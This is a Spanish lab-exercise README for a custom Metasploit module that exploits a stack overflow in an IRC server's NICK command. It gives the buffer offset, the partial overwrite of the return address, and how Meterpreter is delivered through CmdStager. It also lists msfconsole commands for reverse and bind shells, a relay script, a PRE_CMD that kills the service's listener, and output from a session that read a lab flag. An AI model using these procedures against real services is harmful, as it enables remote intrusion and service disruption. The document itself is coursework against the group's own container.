# Ejercicio 3 — Módulo de Metasploit (Tercera Parte)

Módulo de explotación para Metasploit que explota el desbordamiento de pila
del comando `NICK` del binario `irc2.64.bin` proporcionado al grupo **SSI07**
y permite ejecutar payloads de Metasploit, incluido **Meterpreter**.

## Archivos

```
ejer3/
├── README.md
├── relay.py
├── remote_ssi07.rc                                   # recurso para el laboratorio
└── modules/
    ├── exploits/linux/misc/irc2_64_nick_bof.rb      # ENTREGABLE: exploit
    └── auxiliary/scanner/ssi/ssi_ejer3_safe_check.rb # esqueleto original (opcional)
```

El archivo `ssi_ejer3_safe_check.rb` es el esqueleto que ya existía: solo
comprueba una conexión TCP y **no explota nada**. Se conserva como utilidad de
diagnóstico, pero el entregable de la tercera parte es
`irc2_64_nick_bof.rb`.

## Binario objetivo

El binario real del grupo (el que usa el servicio remoto):

- ELF64, enlazado estáticamente, **no PIE**, con símbolos, NX activo.
- Tamaño: 782832 bytes.
- `execute_cmd` en `0x40222f`; `execute_cmd+1` en `0x402230`.
- El manejador de `NICK` hace `sprintf(buf, "%s", token)` sobre
  `rbp-0xc4`, es decir, **196 bytes** hasta el `saved RBP`.

> **Aviso sobre `Descargas/EnviarClaude.7z`:** contiene **otro build** del
> binario (782288 bytes), con `execute_cmd` en `0x402268` y el buffer en
> `rbp-0x144`. En ese build la copia de `NICK` se hace con `printf()` (bug de
> formato), no con `sprintf()`, así que **no es explotable con este
> desbordamiento**. El módulo apunta al binario real del grupo.

## Estrategia

1. Se envía `USER a b c d`, luego un `NICK` desbordado y finalmente `QUIT`.
2. El `NICK` sobrescribe el `saved RBP` y los 3 bytes bajos del `saved RIP` con
   `0x402230` (`execute_cmd+1`). Se usa un byte sacrificable `0x41` seguido de
   un NUL: el propio handler hace `buf[strlen(buf)-1] = 0`, convirtiendo el
   `0x41` en el NUL que completa la dirección `0x00402230`.
3. Se salta el `push rbp` de `execute_cmd` para mantener la pila alineada a 16
   bytes; si se entra en `execute_cmd` (sin `+1`), `do_system` revienta en
   `movaps`.
4. `execute_cmd` ejecuta `system("/bin/sh")` sobre el socket. A partir de ahí
   el módulo tiene un shell.
5. Como el desbordamiento es de cadena C, no se pueden incrustar NULs en
   medio del token para montar una ROP chain completa. Por eso se usa
   `CmdStager`: sube un ELF x64
   (por ejemplo el stager de Meterpreter) a `/tmp`, lo hace ejecutable y lo
   lanza. Así se soportan payloads ELF x64 y, con el target de comando,
   payloads `cmd/unix/*`.

## Instalación

Copia el árbol de módulos al directorio de módulos del usuario:

```bash
mkdir -p ~/.msf4/modules
cp -r modules/* ~/.msf4/modules/
```

En `msfconsole`:

```text
reload_all
```

El módulo también se puede cargar sin instalarlo con `msfconsole -m <ruta>`,
pero en algunas versiones `-m` es poco fiable con la caché de módulos; la
instalación anterior es la recomendada.

## Uso general (red con salida del objetivo permitida)

Si la máquina con Metasploit es alcanzable desde el objetivo, el camino
directo es un payload inverso:

```text
use exploit/linux/misc/irc2_64_nick_bof
set RHOSTS <IP_del_servicio>
set RPORT 4207
set LHOST <IP_de_tu_maquina_en_la_LAN>
set LPORT 4444
set PAYLOAD linux/x64/meterpreter/reverse_tcp
run
```

`RPORT` ya vale `4207` por defecto. El target por defecto (0) es
`Linux Dropper`: sube y ejecuta el ELF del payload.

Si `/tmp` no fuese escribible o ejecutable, se puede cambiar el directorio:

```text
set CMDSTAGER::TEMP /opt/src/bins/ssi07/irc.7
```

### Target de comando

El target 1 permite payloads `cmd/unix/*` (por ejemplo un shell inverso) sin
subir ningún ELF:

```text
set TARGET 1
set PAYLOAD cmd/unix/reverse_bash
set LHOST <IP_de_tu_maquina>
set LPORT 4444
run
```

## Laboratorio SSI07: solo el puerto 4207 está publicado

En el laboratorio real el servicio corre en un contenedor (`172.18.0.2`) y
**la única DNAT publicada es `10.6.31.40:4207 -> 172.18.0.2:42007`**. El
contenedor **no tiene salida** hacia la máquina de Metasploit, así que un
payload inverso (`reverse_tcp`) no puede conectar: se ve el `SYN_SENT` y el
paquete se descarta.

Por tanto hay que usar `bind_tcp`, pero con dos matices:

1. El payload tiene que escuchar en el **42007** interno (el único publicado).
2. Mientras dura la conexión de explotación, el lado servidor de esa conexión
   ya ocupa el puerto local **42007** dentro del contenedor. El stager de
   Metasploit **no usa `SO_REUSEADDR`**, así que su `bind(0.0.0.0:42007)`
   falla con `EADDRINUSE`; acto seguido `listen()` autoasigna un puerto
   efímero y el handler nunca encuentra el stager. Comprobado en local:

   ```text
   BIND FAIL: [Errno 98] Address already in use   (sin SO_REUSEADDR)
   BIND OK                                          (con SO_REUSEADDR)
   ```

La solución implementada en el módulo, con dos opciones que por defecto están
desactivadas (una instalación estándar no cambia de comportamiento):

- `PRE_CMD`: comando que se ejecuta en el shell antes de subir el stager. Se
  usa para matar el `socat` que escucha en el 42007 y liberar el puerto.
- `STAGER_AFTER_CLOSE`: sube el stager pero **no lo ejecuta todavía**; deja un
  vigilante que espera a que desaparezca el socket local del puerto y solo
  entonces lo lanza. Después el módulo cierra la conexión de explotación y
  espera. Así el `bind()` del stager se hace cuando el puerto ya está libre.

### Procedimiento exacto (dos máquinas)

Máquinas del laboratorio (las IPs de XUBUNTU cambian en cada sesión; se
comprueban con `hostname -I`):

- `eim-alu-69224` (`172.18.69.224`): Metasploit, **no** llega a
  `10.6.31.40`. Hacia XUBUNTU sale con la IP `172.18.69.224`.
- `XUBUNTU24-0051`: llega a `10.6.31.40` y a `172.18.69.224`. En la prueba
  final su IP era `172.24.48.89`.

#### 1. Relay en XUBUNTU

El relay publica dos puertos: el de la conexión al IRC y el del handler
`bind_tcp`. Ambos apuntan al mismo `10.6.31.40:4207`.

```bash
cd ~/Escritorio/ssi/ejer3
python3 relay.py --bind-ip 0.0.0.0 14207:10.6.31.40:4207 42007:10.6.31.40:4207
```

Debe mostrar:

```text
[*] Escuchando 0.0.0.0:14207 -> 10.6.31.40:4207
[*] Escuchando 0.0.0.0:42007 -> 10.6.31.40:4207
```

#### 2. Metasploit en eim-alu-69224

El repositorio incluye `remote_ssi07.rc` con estos mismos valores; se puede
lanzar directamente con `msfconsole -q -r remote_ssi07.rc`. Si cambian las
IPs, se copian las líneas equivalentes:

```text
use exploit/linux/misc/irc2_64_nick_bof
set RHOSTS 172.24.48.89
set RPORT 14207
set LPORT 42007
set PAYLOAD linux/x64/meterpreter/bind_tcp
set PRE_CMD "P=$(pgrep -o -u ssi07 -f TCP-LISTEN:42007); echo KILLING=$P; kill -9 $P"
set STAGER_AFTER_CLOSE true
set WfsDelay 60
run
```

Notas:

- `RHOSTS`/`RPORT` apuntan al relay, no al objetivo.
- `LPORT 42007` es el puerto donde escuchará el stager y al que se conectará
  el handler a través del relay.
- `PRE_CMD` mata el **listener** de `socat` (el proceso más antiguo que
  coincide). El hijo de `socat` que atiende nuestra conexión no tiene el
  socket de escucha, así que matar al padre libera el 42007 sin cortar el
  shell.
- `pgrep -o` elige el proceso más antiguo, que es el listener; los hijos
  creados por `fork` son posteriores.
- `STAGER_AFTER_CLOSE` es imprescindible aquí: sin él, el `bind()` del stager
  falla porque la conexión de explotación sigue ocupando el 42007 local.
- Si el `pgrep` del contenedor no soportase `-o`, se puede usar el equivalente
  `P=$(pgrep -u ssi07 -f TCP-LISTEN:42007 | sort -n | head -1)`, que elige el
  PID más bajo (el listener se arrancó antes que sus hijos).

Salida esperada (resumida):

```text
[*] Enviando USER + NICK (overflow) + QUIT...
[*] Ejecutando PRE_CMD: ...
[*] Subiendo payload con CmdStager (linux/x64/meterpreter/bind_tcp)...
[*] Esperando a cerrar la conexion para lanzar el stager en el puerto 42007...
[*] Started bind TCP handler against 172.24.48.89:42007
[*] Sending stage (...) to 172.24.48.89
[*] Meterpreter session 1 opened (...)
```

Resultado real de la prueba (12/12/2026), con XUBUNTU en `172.24.48.89`
y el relay reenviando a `10.6.31.40:4207`:

```text
[*] Started bind TCP handler against 172.24.48.89:42007
[*] Sending stage (3106788 bytes) to 172.24.48.89
[*] Meterpreter session 1 opened (172.18.69.224:34369 -> 172.24.48.89:42007)
```

```text
meterpreter > cat /flags/ssi07_flag.txt
trabajo{fd9163b098c57555d01748e1c8838224}
```

### Si Metasploit no encuentra el módulo

Al arrancar con `-r`, `use exploit/linux/misc/irc2_64_nick_bof` puede fallar
con `No results from search` aunque el archivo esté en `~/.msf4/modules/` y
`use` funcionase en una ejecución anterior. Es la caché de módulos: dentro de
`msfconsole` se ejecuta `reload_all` y se vuelve a intentar. También sirve
borrar `~/.msf4/store` y `~/.msf4/bootsnap_cache` antes de arrancar.

El antiguo `ssi_ejer3_safe_check.rb` de `~/.msf4/modules/auxiliary/scanner/ssi/`
**abortaba `reload_all`** (`undefined method 'new' for Msf::OptRhosts`); ya
está corregido en el repositorio. Si se conserva una copia antigua en
`~/.msf4`, hay que reemplazarla por la actual o borrarla:

```bash
rm -f ~/.msf4/modules/auxiliary/scanner/ssi/ssi_ejer3_safe_check.rb
```

Ese auxiliar es solo un comprobador TCP; no interviene en la explotación.

Al abrirse la sesión, `run` interactúa automáticamente con el primer
Meterpreter, así que el prompt pasa a ser el de la sesión. Dentro:

```text
cat /flags/ssi07_flag.txt
```

Si no se ha entrado automáticamente:

```text
sessions -i 1
cat /flags/ssi07_flag.txt
```

### Efecto secundario: el servicio IRC queda caído

`PRE_CMD` mata el `socat` del grupo y `execute.sh` del contenedor no lo
reinicia (solo lo arranca una vez). Mientras la sesión de Meterpreter está
abierta, el stager mantiene el 42007 en `LISTEN`, así que tampoco se puede
levantar otro `socat` en ese puerto. Es un efecto asumible para la entrega
(el puerto es del propio grupo SSI07), pero conviene saberlo: si se necesita
el servicio de nuevo, hay que reiniciar el contenedor del grupo o relanzar
`execute.sh`.

Tras la prueba verificada del 12/12/2026 el `socat` del grupo quedó muerto y
sustituido por el stager mientras duró la sesión; para dejar el servicio
operativo de nuevo hay que reiniciar el contenedor (o relanzar `execute.sh`).

### Reintentos

El módulo mata el `socat` al principio, así que **cada intento consume el
servicio**. Antes de lanzar el definitivo, comprueba el relay y que el módulo
carga bien (`use exploit/linux/misc/irc2_64_nick_bof`, `check`). Si un intento
falla:

- El servicio IRC ya está caído; hay que reiniciar el contenedor del grupo
  para volver a probar (o relanzar `execute.sh`).
- El handler `bind_tcp` solo se registra una vez por `RHOST:LPORT` dentro de
  una misma sesión de `msfconsole`; no basta con repetir `run`. Cierra
  `msfconsole` y vuelve a empezar.

## Relay TCP (si Metasploit no llega al objetivo)

`relay.py` se ejecuta en una máquina que sí llega al objetivo y que también
puede hablar con la máquina de Metasploit. No necesita privilegios porque usa
puertos > 1024.

Cada argumento es `PUERTO_LOCAL:HOST_DESTINO:PUERTO_DESTINO`. Sin argumentos
levanta el escenario de payload inverso:

```text
14207 -> 10.6.31.40:4207      (conexión del módulo al servicio IRC)
14444 -> 172.18.69.224:14444  (conexión de vuelta del payload)
```

```bash
python3 relay.py
# o explícito:
python3 relay.py --bind-ip 0.0.0.0 14207:10.6.31.40:4207 14444:172.18.69.224:14444
```

En `eim-alu-69224`:

```text
set RHOSTS <IP_actual_de_XUBUNTU>
set RPORT 14207
set LHOST <IP_actual_de_XUBUNTU>
set LPORT 14444
set ReverseListenerBindAddress 0.0.0.0
set PAYLOAD linux/x64/meterpreter/reverse_tcp
```

`ReverseListenerBindAddress 0.0.0.0` es imprescindible: el payload lleva
incrustada la IP del relay (la de XUBUNTU), que no existe en la máquina de
Metasploit, así que el handler debe escuchar en todas las interfaces.

El relay debe seguir ejecutándose durante toda la sesión. Comprobado en local
con el binario vulnerable: Meterpreter abre sesión a través del relay y
ejecuta comandos (`sessions -c "id" -i 1`).

## Prueba local (recomendada antes de lanzar contra el remoto)

### Payload inverso

```bash
cd ~/Escritorio/ssi/ejer2
socat TCP-LISTEN:4207,reuseaddr,fork EXEC:./irc2.64.bin
```

En otra terminal, `msfconsole`:

```text
use exploit/linux/misc/irc2_64_nick_bof
set RHOSTS 127.0.0.1
set RPORT 4207
set LHOST 127.0.0.1
set LPORT 4444
set PAYLOAD linux/x64/meterpreter/reverse_tcp
run
```

Resultado comprobado en local:

- Target 0 (`linux/x64/meterpreter/reverse_tcp`): **Meterpreter x64/linux**
  abierto (`Meterpreter session 1 opened`).
- Target 1 (`cmd/unix/reverse_bash`): **Command shell session** abierta.

### Reproducir el caso del laboratorio (bind en el mismo puerto)

Sirve para validar `PRE_CMD` + `STAGER_AFTER_CLOSE` sin tocar el remoto:

```text
use exploit/linux/misc/irc2_64_nick_bof
set RHOSTS 127.0.0.1
set RPORT 4207
set LPORT 4207
set PAYLOAD linux/x64/meterpreter/bind_tcp
set PRE_CMD "P=$(pgrep -o -x socat); echo KILLING=$P; kill -9 $P"
set STAGER_AFTER_CLOSE true
set WfsDelay 40
run
```

En local hay que usar `-x socat` (no `-f TCP-LISTEN:4207`): la propia línea de
comandos del shell que lanza `socat` también contiene ese texto y `pgrep -f`
podría matar al lanzador en vez de al listener. En el contenedor no ocurre
porque el shell remoto es `/bin/sh` sin ese texto en `argv`, pero `-x socat`
también es válido allí si el usuario `ssi07` solo tiene ese servicio.

Resultado comprobado en local: la sesión de Meterpreter se abre igualmente
con el payload `bind_tcp` escuchando en el mismo puerto que el servicio.

También se validó el circuito completo Metasploit -> relay -> stager `bind`
en una sola máquina usando IPv6 para el relay (`--bind-ip ::1`): así su
listener 42007 no colisiona con el 42007 IPv4 del stager. Con
`RHOSTS ::1`, `RPORT 14207` y `LPORT 42007`, el relay reenvía el exploit a
`127.0.0.1:4207` y la conexión del handler a `127.0.0.1:42007`; la sesión de
Meterpreter se abrió correctamente.

## Verificación técnica

Comandos útiles para justificar el offset y la dirección:

```bash
file irc2.64.bin
readelf -h irc2.64.bin | grep Type          # EXEC -> no PIE
nm irc2.64.bin | grep -E 'execute_cmd|start_irc'

# Buffer en rbp-0xc4 y sprintf sin límite:
objdump -d irc2.64.bin --start-address=0x401c40 --stop-address=0x401c90

# execute_cmd y alineación:
objdump -d irc2.64.bin --start-address=0x40222f --stop-address=0x402245
```

El offset es `0xc4 = 196` bytes hasta `saved RBP`; el `saved RIP` está 8 bytes
después. La dirección de retorno se escribe parcialmente porque los bytes
altos del `saved RIP` original ya son cero.
